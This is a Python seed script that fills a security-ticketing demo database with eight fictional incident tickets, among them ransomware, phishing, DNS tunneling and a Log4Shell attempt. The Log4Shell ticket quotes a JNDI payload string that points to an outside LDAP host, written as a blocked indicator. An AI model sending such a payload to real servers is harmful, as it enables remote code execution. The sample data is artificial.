"""Seed script — inserts realistic sample security tickets for demo."""
import asyncio
import sys
import os

sys.path.insert(0, os.path.dirname(os.path.dirname(__file__)))

from backend.database import init_db, AsyncSessionLocal
from backend.models import TicketCreate, Severity, TicketCategory
from backend.ticket_service import TicketService

SAMPLE_TICKETS = [
    TicketCreate(
        title="Ransomware detected on PROD-DB-01",
        description=(
            "EDR alert: ransomware process 'WannaCry.exe' detected on PROD-DB-01 at 03:14 UTC. "
            "Multiple files renamed with .wcry extension. Process spawned from winword.exe via "
            "malicious macro in finance attachment. Network shares also being encrypted."
        ),
        severity=Severity.CRITICAL,
        category=TicketCategory.MALWARE,
        source_ip="10.0.1.45",
        source_host="PROD-DB-01",
        affected_assets="PROD-DB-01, FINANCE-FS-01, BACKUP-NAS",
        tags="ransomware,malware,critical-incident",
    ),
    TicketCreate(
        title="Phishing campaign targeting finance team",
        description=(
            "12 employees in finance received identical phishing emails impersonating CFO. "
            "Subject: 'URGENT: Wire transfer approval required'. 3 users clicked the link, "
            "2 entered O365 credentials. Sender IP: 45.33.32.156 (Linode). Domain: "
            "'company-secure-portal[.]com' registered 2 days ago."
        ),
        severity=Severity.HIGH,
        category=TicketCategory.PHISHING,
        source_ip="45.33.32.156",
        affected_assets="finance-users@company.com (12 recipients)",
        tags="phishing,credential-theft,social-engineering",
    ),
    TicketCreate(
        title="Brute force SSH attack on bastion host",
        description=(
            "Failed SSH login attempts from 198.51.100.23: 847 attempts in 10 minutes targeting "
            "bastion-01. Username list includes 'root', 'admin', 'svc-backup'. "
            "IDS alert: SSH brute force pattern. Attacker used rotating IPs from same /24 subnet."
        ),
        severity=Severity.MEDIUM,
        category=TicketCategory.UNAUTHORIZED_ACCESS,
        source_ip="198.51.100.23",
        source_host="bastion-01",
        affected_assets="bastion-01 (public SSH, port 22)",
        tags="brute-force,ssh,unauthorized-access",
    ),
    TicketCreate(
        title="Unusual outbound data transfer to unknown S3 bucket",
        description=(
            "DLP alert: 2.3GB transferred from app-server-03 to external S3 bucket "
            "'backup-temp-xk9f2.s3.amazonaws.com' (not owned by company) between 02:00-04:00 UTC. "
            "Transfer initiated by service account 'svc-app-data'. No authorized backup job scheduled."
        ),
        severity=Severity.HIGH,
        category=TicketCategory.DATA_EXFILTRATION,
        source_ip="10.0.2.100",
        source_host="app-server-03",
        affected_assets="app-server-03, customer PII database",
        tags="data-exfiltration,s3,dlp-alert",
    ),
    TicketCreate(
        title="DDoS attack on API gateway — 850K req/min",
        description=(
            "API gateway receiving 850,000 requests/minute from distributed sources (45 countries). "
            "Attack vector: HTTP flood targeting /api/auth/login endpoint. Response time degraded "
            "from 120ms to 8500ms. CDN rate limiting partially effective. Origin IP being probed."
        ),
        severity=Severity.HIGH,
        category=TicketCategory.DDOS,
        source_ip="Multiple",
        affected_assets="api.company.com, CDN edge nodes, API gateway",
        tags="ddos,http-flood,availability",
    ),
    TicketCreate(
        title="Log4Shell exploitation attempt on prod web server",
        description=(
            "WAF blocked 34 Log4Shell (CVE-2021-44228) exploitation attempts against web-prod-02. "
            "Payload in User-Agent: '${jndi:ldap://185.220.101.45/exploit}'. "
            "Some requests bypassed WAF obfuscation filters. Manual verification of server logs needed."
        ),
        severity=Severity.HIGH,
        category=TicketCategory.VULNERABILITY,
        source_ip="185.220.101.45",
        source_host="web-prod-02",
        affected_assets="web-prod-02 (Java 11, Log4j 2.14.1)",
        tags="log4shell,cve-2021-44228,exploitation-attempt",
    ),
    TicketCreate(
        title="Privileged account accessed outside business hours",
        description=(
            "Domain Admin account 'jsmith-adm' logged in at 02:47 UTC from IP 172.16.100.50 "
            "(internal). User claims no knowledge of access. Last known activity was 18:00 UTC "
            "prior day. Account accessed AD, file shares, and backup system. MFA not triggered."
        ),
        severity=Severity.HIGH,
        category=TicketCategory.INSIDER_THREAT,
        source_ip="172.16.100.50",
        affected_assets="Active Directory, file shares, backup system",
        tags="insider-threat,privileged-access,after-hours",
    ),
    TicketCreate(
        title="DNS tunneling detected from developer workstation",
        description=(
            "Network monitoring detected anomalous DNS query patterns from DEV-WS-14: "
            "249 TXT record queries to 'data.exfil-domain[.]net' subdomain in 30 minutes. "
            "Average query size 180 bytes (normal: 30 bytes). Indicative of DNS tunneling C2."
        ),
        severity=Severity.MEDIUM,
        category=TicketCategory.NETWORK_ANOMALY,
        source_ip="10.10.5.14",
        source_host="DEV-WS-14",
        affected_assets="DEV-WS-14 (developer workstation)",
        tags="dns-tunneling,c2,network-anomaly",
    ),
]


async def seed():
    print("Initializing database...")
    await init_db()

    async with AsyncSessionLocal() as session:
        svc = TicketService(session)
        print(f"Seeding {len(SAMPLE_TICKETS)} sample tickets...")
        for i, ticket_data in enumerate(SAMPLE_TICKETS, 1):
            ticket = await svc.create_ticket(ticket_data)
            await session.commit()
            print(f"  [{i}/{len(SAMPLE_TICKETS)}] Created {ticket.ticket_id}: {ticket.title[:50]}")

    print("\n✓ Seed complete!")
    print("  Run 'make api' then visit http://localhost:8001")


if __name__ == "__main__":
    asyncio.run(seed())
